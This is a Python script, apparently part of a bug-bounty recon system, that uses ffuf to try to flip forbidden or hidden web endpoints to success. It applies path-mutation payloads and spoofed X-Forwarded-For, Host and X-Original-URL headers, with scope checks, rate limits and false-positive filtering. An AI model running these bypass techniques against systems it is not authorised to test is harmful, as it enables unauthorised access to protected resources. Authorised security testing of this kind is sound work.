#!/usr/bin/env python3
"""
bypass403_run.py -- opt-in, bounded 403/401/404 bypass prober for the heavy worker.

The content lane already *records* forbidden endpoints (401/403) but never tries
to defeat them. This lane takes those observed forbidden/hidden endpoints and, for
each one, asks ffuf to try to flip it to a success response using two target-agnostic
technique families:

  1. PATH fuzzing  -- the same path mutated (trailing dot/slash, %2e, ;/ , case,
     extension bolt-ons, double-encoding ...). `ffuf -u host/FUZZ -w <mutations>`.
  2. HEADER / Host-header injection -- spoofed-origin IP headers (X-Forwarded-For
     and friends, value 127.0.0.1), Host-header injection (Host / X-Forwarded-Host
     = localhost) and URL-override headers (X-Original-URL / X-Rewrite-URL = /path).
     Each family is one `ffuf -u host/path -H "FUZZ: <val>" -w <header-names>` run.

Candidates are entirely behavior-driven and target-agnostic: forbidden endpoints
observed by the content lane (Finding source=content, status 401/403), plus Http
roots whose status_code is 401/403, plus a small curated "interesting" seed list
fuzzed once per host to surface 401/403/404 targets (this is the path-discovery
part, and gives 404-bypass coverage). No program or host is ever hardcoded.

False-positive control -- the core problem with 403-bypass tooling:
  * A baseline ffuf pass (real path + a random control path, `-mc all`) learns the
    forbidden status/length and the host's "nothing here" signature.
  * If the random control path already returns 2xx, the host is a catch-all / soft-404
    and is skipped entirely (a "bypass" would be meaningless).
  * The real path must still be 401/403/404 right now (re-confirmed, not trusted from
    a stale finding) before any mutation is attempted.
  * A mutation counts as a bypass only when it returns 2xx AND its body length differs
    from both the forbidden baseline and the control response. 3xx results are recorded
    as info only (login redirects are the dominant FP) and never alert.

Findings use source "bypass": a defeated 401/403 is high, a defeated 404 is medium.
ffuf does not follow redirects, so a redirect to another host is never requested.

This lane is NOT in WATCH_HEAVY_LANES by default. Add `bypass` explicitly to enable.

Usage:
  python3 scripts/bypass403_run.py --max-minutes 20

Env knobs:
  BYPASS_BATCH_HOSTS   hosts per run (default 15)
  BYPASS_HOST_TIMEOUT  hard cap seconds per host (default 300)
  BYPASS_PATHS_PER_HOST  max forbidden paths probed per host (default 8)
  BYPASS_RATE          ffuf requests per second (default 10)
  BYPASS_THREADS       ffuf concurrent threads (default 5)
  BYPASS_RESCAN_DAYS   re-probe a host after this many days (default 21)
  BYPASS_SEED_WORDLIST curated interesting-path seed list
                       (default wordlists/bypass_seed.txt; skipped if absent)
"""
import argparse
import json
import os
import shutil
import sys
import tempfile
import uuid
from datetime import datetime, timedelta
from urllib.parse import urlparse

sys.path.append(os.path.abspath(os.path.join(os.path.dirname(__file__), '..')))

from mongoengine import Q  # noqa: E402

from database.db import Http, Finding, upsert_finding  # noqa: E402
from utils.common import require_tools  # noqa: E402
from utils.recon import (  # noqa: E402
    Deadline, alert, env_int, host_of, in_scope, log, meets_floor, run_tool, scope_index,
)

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), '..'))
WL = os.path.join(ROOT, "wordlists")
IP_HEADERS = os.path.join(WL, "bypass_ip_headers.txt")
HOST_HEADERS = os.path.join(WL, "bypass_host_headers.txt")
URL_HEADERS = os.path.join(WL, "bypass_url_headers.txt")
DEFAULT_SEED = os.path.join(WL, "bypass_seed.txt")

# Success codes that would mean the control was defeated.
SUCCESS = {200, 206}
REDIRECT = {301, 302, 307, 308}
FORBIDDEN = {401, 403, 404}
MIN_HOST_BUDGET_S = 40
GRACE_S = 15


# ---------------------------------------------------------------- mutations ---

def path_mutations(path):
    """Target-agnostic path mutations for a forbidden path P (no leading slash)."""
    p = path.strip("/")
    if not p:
        return []
    seen, out = set(), []

    def add(v):
        v = v.lstrip("/")
        if v and v not in seen:
            seen.add(v)
            out.append(v)

    add(p + "/")
    add(p + "/.")
    add("./" + p)
    add("./" + p + "/./")
    add(p + "//")
    add("/" + p + "//")
    add("//" + p)
    add(p + "/./")
    add(p + ";/")
    add(p + "/;/")
    add(p + "/..;/")
    add(p + "..;/")
    add("%2e/" + p)
    add("/%2e/" + p)
    add(p + "%2e")
    add(p + "%2f")
    add("/%2f/" + p)
    add(p + "%20")
    add(p + "%09")
    add(p + "%00")
    add(p + "?")
    add(p + "??")
    add(p + "#")
    add(p + "/~")
    add(p + "/*")
    add(p + ".json")
    add(p + ".html")
    add(p + ".php")
    add(p + ";.css")
    add(p.upper())
    if p != p.swapcase():
        add(p.swapcase())
    if "." in p:                       # double-encode the dots
        add(p.replace(".", "%252e"))
    add(p[:1].swapcase() + p[1:])      # toggle first char case
    return out


# ------------------------------------------------------------------- ffuf -----

def _results(path):
    if not os.path.exists(path):
        return []
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            return json.load(fh).get("results") or []
    except (ValueError, AttributeError):
        return []


def _ffuf(argv, timeout_s, out_file):
    base = [
        "ffuf", "-noninteractive", "-s",
        "-t", str(env_int("BYPASS_THREADS", 5)),
        "-rate", str(env_int("BYPASS_RATE", 10)),
        "-timeout", "8", "-maxtime", str(max(8, timeout_s - GRACE_S)),
        "-o", out_file, "-of", "json",
    ]
    rc, _ = run_tool(base + argv, timeout_s, quiet=True)
    return rc, _results(out_file)


def _kw(r):
    return (r.get("input") or {}).get("FUZZ") or ""


def baseline(url, path, budget, tmp):
    """Return (forbidden_status, forbidden_len, control_len, catch_all)."""
    control = uuid.uuid4().hex[:18]
    wl = os.path.join(tmp, "base.txt")
    with open(wl, "w") as fh:
        fh.write(path.strip("/") + "\n" + control + "\n")
    _, res = _ffuf(["-u", f"{url.rstrip('/')}/FUZZ", "-w", f"{wl}:FUZZ", "-mc", "all"],
                   min(30, budget), os.path.join(tmp, "base.json"))
    f_status = f_len = c_status = c_len = None
    for r in res:
        if _kw(r) == control:
            c_status, c_len = r.get("status"), r.get("length")
        else:
            f_status, f_len = r.get("status"), r.get("length")
    catch_all = c_status in SUCCESS
    return f_status, f_len, c_len, catch_all


def run_family(url_tmpl, wl_path, header, budget, tmp, tag):
    """One ffuf run. url_tmpl may contain FUZZ (path) or not (header fuzz)."""
    if not os.path.exists(wl_path):
        return []
    out = os.path.join(tmp, f"{tag}.json")
    argv = ["-u", url_tmpl, "-w", f"{wl_path}:FUZZ",
            "-mc", "200,206,301,302,307,308"]
    if header:
        argv += ["-H", header]
    else:
        argv += ["-ac"]               # auto-calibrate wildcard for path fuzzing
    _, res = _ffuf(argv, budget, out)
    return res


def collect(url, path, orig_status, budget, tmp):
    """Probe one forbidden endpoint. Returns list of bypass dicts."""
    f_status, f_len, c_len, catch_all = baseline(url, path, budget, tmp)
    if catch_all:
        log(f"    catch-all host, skip: {url}/{path}")
        return []
    if f_status not in FORBIDDEN:
        return []                      # no longer forbidden; nothing to bypass

    mut_wl = os.path.join(tmp, "mut.txt")
    muts = path_mutations(path)
    with open(mut_wl, "w") as fh:
        fh.write("\n".join(muts) + "\n")

    base = url.rstrip("/")
    runs = [
        ("path", run_family(f"{base}/FUZZ", mut_wl, None, budget, tmp, "path")),
        ("iphdr", run_family(f"{base}/{path.lstrip('/')}", IP_HEADERS,
                             "FUZZ: 127.0.0.1", budget, tmp, "iph")),
        ("hosthdr", run_family(f"{base}/{path.lstrip('/')}", HOST_HEADERS,
                               "FUZZ: localhost", budget, tmp, "hh")),
        ("urlhdr", run_family(f"{base}/", URL_HEADERS,
                              f"FUZZ: /{path.lstrip('/')}", budget, tmp, "uh")),
    ]

    hits, seen_len = [], set()
    for technique, res in runs:
        for r in res:
            st, ln = r.get("status"), r.get("length")
            kw = _kw(r)
            if st in SUCCESS and ln not in (f_len, c_len) and ln not in seen_len:
                seen_len.add(ln)
                hits.append({
                    "technique": technique, "mutation": kw, "status": st,
                    "length": ln, "redirect": False,
                    "where": r.get("url") or f"{base}/{path}",
                })
            elif st in REDIRECT:
                loc = r.get("redirectlocation") or ""
                # only a same-origin redirect that still points at the path is notable
                if path.strip("/") and path.strip("/").split("/")[0] in loc:
                    hits.append({
                        "technique": technique, "mutation": kw, "status": st,
                        "length": ln, "redirect": True, "where": loc,
                    })
    return hits


# --------------------------------------------------------------- candidates ---

def candidates_for_host(http, limit):
    """Forbidden (path, orig_status) pairs for this host, from stored findings."""
    out, seen = [], set()
    root = urlparse(http.url).path or "/"
    if http.status_code in FORBIDDEN:
        out.append((root, http.status_code))
        seen.add(root.strip("/"))
    q = Finding.objects(
        program_name=http.program_name, source="content",
        target=http.url, extra__status__in=[401, 403],
    ).only("name", "extra").limit(limit * 3)
    for f in q:
        name = (f.name or "").strip()
        key = name.strip("/")
        if not key or key in seen:
            continue
        seen.add(key)
        out.append((name, (f.extra or {}).get("status") or 403))
        if len(out) >= limit:
            break
    return out


def seed_discover(url, seed_wl, budget, tmp):
    """Fuzz a small curated list to surface fresh 401/403/404 targets (incl. 404s)."""
    if not seed_wl or not os.path.exists(seed_wl):
        return []
    out = os.path.join(tmp, "seed.json")
    _, res = _ffuf(["-u", f"{url.rstrip('/')}/FUZZ", "-w", f"{seed_wl}:FUZZ",
                    "-mc", "401,403,404"], min(45, budget), out)
    found = []
    for r in res:
        if r.get("status") in FORBIDDEN:
            found.append((_kw(r), r.get("status")))
    return found


# ------------------------------------------------------------------- persist --

def persist(http, path, orig_status, hits):
    new = 0
    real = [h for h in hits if not h["redirect"]]
    severity = "high" if orig_status in (401, 403) else "medium"
    for h in (real or hits):
        sev = severity if not h["redirect"] else "info"
        is_new = upsert_finding({
            "program_name": http.program_name,
            "scope": http.scope,
            "target": http.url,
            "source": "bypass",
            "name": f"[{h['technique']}] /{path.lstrip('/')} ({orig_status}->{h['status']})",
            "severity": sev,
            "matched": h["where"],
            "extra": {
                "orig_status": orig_status, "new_status": h["status"],
                "technique": h["technique"], "mutation": h["mutation"],
                "length": h["length"],
            },
        })
        if is_new:
            new += 1
            if meets_floor(sev):
                alert(f"[bypass] {sev.upper()} · {orig_status}->{h['status']} "
                      f"· {h['technique']} · {h['where']} · ({h['mutation']})")
    return new


# ---------------------------------------------------------------------- run ---

def run(deadline, index, cutoff, tmp, seed_wl):
    docs = list(
        Http.objects(url__exists=True, url__ne=None)
        .filter(Q(last_bypass_run=None) | Q(last_bypass_run__lt=cutoff))
        .order_by("last_bypass_run", "-created_date")
        .limit(env_int("BYPASS_BATCH_HOSTS", 15))
    )
    host_timeout = env_int("BYPASS_HOST_TIMEOUT", 300)
    per_host = env_int("BYPASS_PATHS_PER_HOST", 8)
    hosts = findings_total = 0

    for doc in docs:
        if deadline.expired():
            break
        host = host_of(doc.url) or doc.subdomain
        scopes, ooscopes = index.get(doc.program_name, ([], []))
        if not in_scope(host, scopes, ooscopes):
            Http.objects(id=doc.id).update(set__last_bypass_run=datetime.now())
            continue
        if deadline.remaining(host_timeout) < MIN_HOST_BUDGET_S:
            break

        log(f"--- bypass host: {doc.url}")
        cands = candidates_for_host(doc, per_host)
        if len(cands) < per_host:
            seen = {c[0].strip("/") for c in cands}
            for name, st in seed_discover(doc.url, seed_wl,
                                          deadline.remaining(host_timeout), tmp):
                if name.strip("/") not in seen:
                    cands.append(("/" + name.lstrip("/"), st))
                if len(cands) >= per_host:
                    break

        for path, orig_status in cands[:per_host]:
            if deadline.expired():
                break
            budget = deadline.remaining(host_timeout)
            if budget < MIN_HOST_BUDGET_S:
                break
            hits = collect(doc.url, path, orig_status,
                           max(40, min(90, budget)), tmp)
            if hits:
                findings_total += persist(doc, path, orig_status, hits)

        Http.objects(id=doc.id).update(set__last_bypass_run=datetime.now())
        hosts += 1

    log(f"=== bypass pass: {hosts} hosts probed, {findings_total} new findings ===")
    return hosts


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--max-minutes", type=float, default=None)
    args = parser.parse_args()

    require_tools(["ffuf"])
    seed_wl = os.environ.get("BYPASS_SEED_WORDLIST", DEFAULT_SEED)

    deadline = Deadline(args.max_minutes)
    index = scope_index()
    cutoff = datetime.now() - timedelta(days=env_int("BYPASS_RESCAN_DAYS", 21))

    tmp = tempfile.mkdtemp(prefix="watch-bypass-")
    try:
        run(deadline, index, cutoff, tmp, seed_wl)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


if __name__ == "__main__":
    main()
